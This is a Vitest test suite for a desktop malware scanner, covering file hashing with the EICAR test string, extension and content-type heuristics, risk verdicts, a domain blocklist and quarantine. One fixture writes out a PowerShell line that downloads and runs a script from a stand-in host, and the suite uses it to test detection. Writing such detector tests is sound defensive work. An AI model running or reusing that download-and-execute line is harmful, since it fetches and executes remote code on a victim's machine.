import { describe, it, expect, beforeEach, afterEach } from 'vitest';
import { mkdtemp, writeFile, rm } from 'fs/promises';
import { tmpdir } from 'os';
import * as path from 'path';
import { hashFile, hashBuffer } from '../desktop/scanner/hashScanner';
import { runHeuristics, checkDoubleExtension, checkExecutableExtension } from '../desktop/scanner/heuristics';
import { assessFile } from '../desktop/scanner/riskEngine';
import { Blocklist } from '../desktop/scanner/blocklist';
import { checkUrl } from '../desktop/scanner/urlScanner';
import { moveToQuarantine, restoreFromQuarantine } from '../desktop/scanner/quarantine';

const EICAR = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
const EICAR_SHA256 = '275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f';

let dir: string;

beforeEach(async () => {
  dir = await mkdtemp(path.join(tmpdir(), 'athoes-test-'));
});

afterEach(async () => {
  await rm(dir, { recursive: true, force: true });
});

async function makeBlocklist(): Promise<Blocklist> {
  const bl = new Blocklist(path.join(dir, 'hashes.json'), path.join(dir, 'domains.json'));
  await bl.load();
  return bl;
}

describe('hashScanner', () => {
  it('hashes a file to match a known digest', async () => {
    const file = path.join(dir, 'eicar.txt');
    await writeFile(file, EICAR);
    expect(await hashFile(file)).toBe(EICAR_SHA256);
    expect(hashBuffer(Buffer.from(EICAR))).toBe(EICAR_SHA256);
  });
});

describe('heuristics', () => {
  it('flags a raw executable extension', () => {
    expect(checkExecutableExtension('setup.exe')?.code).toBe('executable-extension');
    expect(checkExecutableExtension('readme.txt')).toBeNull();
  });

  it('flags a double-extension masquerade as critical', () => {
    const reason = checkDoubleExtension('invoice.pdf.exe');
    expect(reason?.code).toBe('double-extension-masquerade');
    expect(reason?.severity).toBe('critical');
    expect(checkDoubleExtension('archive.tar.gz')).toBeNull();
  });

  it('detects an MZ header disguised as a pdf', async () => {
    const file = path.join(dir, 'invoice.pdf');
    await writeFile(file, Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03]));
    const reasons = await runHeuristics(file, 'invoice.pdf');
    expect(reasons.some((r) => r.code === 'content-type-mismatch')).toBe(true);
  });

  it('leaves a genuine pdf alone', async () => {
    const file = path.join(dir, 'real.pdf');
    await writeFile(file, '%PDF-1.4 not actually a full pdf but not an MZ header either');
    const reasons = await runHeuristics(file, 'real.pdf');
    expect(reasons).toHaveLength(0);
  });

  it('flags a powershell downloader pattern', async () => {
    const file = path.join(dir, 'run.ps1');
    await writeFile(file, 'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/x.ps1")');
    const reasons = await runHeuristics(file, 'run.ps1');
    expect(reasons.some((r) => r.code === 'suspicious-script-pattern')).toBe(true);
  });
});

describe('riskEngine', () => {
  it('marks the EICAR test file malicious via hash match', async () => {
    const blocklist = await makeBlocklist();
    await blocklist.addHash(EICAR_SHA256, 'EICAR standard antivirus test file');
    const file = path.join(dir, 'eicar.com');
    await writeFile(file, EICAR);

    const result = await assessFile(file, blocklist);
    expect(result.verdict).toBe('malicious');
    expect(result.sha256).toBe(EICAR_SHA256);
    expect(result.reasons.some((r) => r.code === 'known-malicious-hash')).toBe(true);
  });

  it('marks a masqueraded executable malicious via heuristics alone', async () => {
    const blocklist = await makeBlocklist();
    const file = path.join(dir, 'invoice.pdf.exe');
    await writeFile(file, 'MZ-not-a-real-pe-but-fine-for-name-check');
    const result = await assessFile(file, blocklist);
    expect(result.verdict).toBe('malicious');
  });

  it('marks a plain executable as suspicious, not malicious', async () => {
    const blocklist = await makeBlocklist();
    const file = path.join(dir, 'installer.exe');
    await writeFile(file, 'not-actually-a-pe-header');
    const result = await assessFile(file, blocklist);
    expect(result.verdict).toBe('suspicious');
  });

  it('marks an ordinary text file clean', async () => {
    const blocklist = await makeBlocklist();
    const file = path.join(dir, 'notes.txt');
    await writeFile(file, 'just some notes');
    const result = await assessFile(file, blocklist);
    expect(result.verdict).toBe('clean');
    expect(result.reasons).toHaveLength(0);
  });
});

describe('urlScanner', () => {
  it('blocks an exact and subdomain match', async () => {
    const blocklist = await makeBlocklist();
    await blocklist.addDomain('evil.example', 'test entry');

    expect(checkUrl('https://evil.example/path', blocklist).blocked).toBe(true);
    expect(checkUrl('https://sub.evil.example/path', blocklist).blocked).toBe(true);
    expect(checkUrl('https://notevil.example/path', blocklist).blocked).toBe(false);
  });

  it('does not throw on a malformed url', async () => {
    const blocklist = await makeBlocklist();
    expect(checkUrl('not a url', blocklist).blocked).toBe(false);
  });
});

describe('quarantine', () => {
  it('moves a file out and restores it byte-for-byte', async () => {
    const original = path.join(dir, 'threat.exe');
    const content = Buffer.from('totally-a-threat-payload');
    await writeFile(original, content);

    const qDir = path.join(dir, 'quarantine');
    const qPath = await moveToQuarantine(original, qDir, 'test-id');

    // Original is gone.
    await expect(hashFile(original)).rejects.toThrow();

    const restored = path.join(dir, 'restored.exe');
    await restoreFromQuarantine(qPath, restored, qDir);
    const restoredContent = await import('fs/promises').then((m) => m.readFile(restored));
    expect(restoredContent.equals(content)).toBe(true);
  });
});
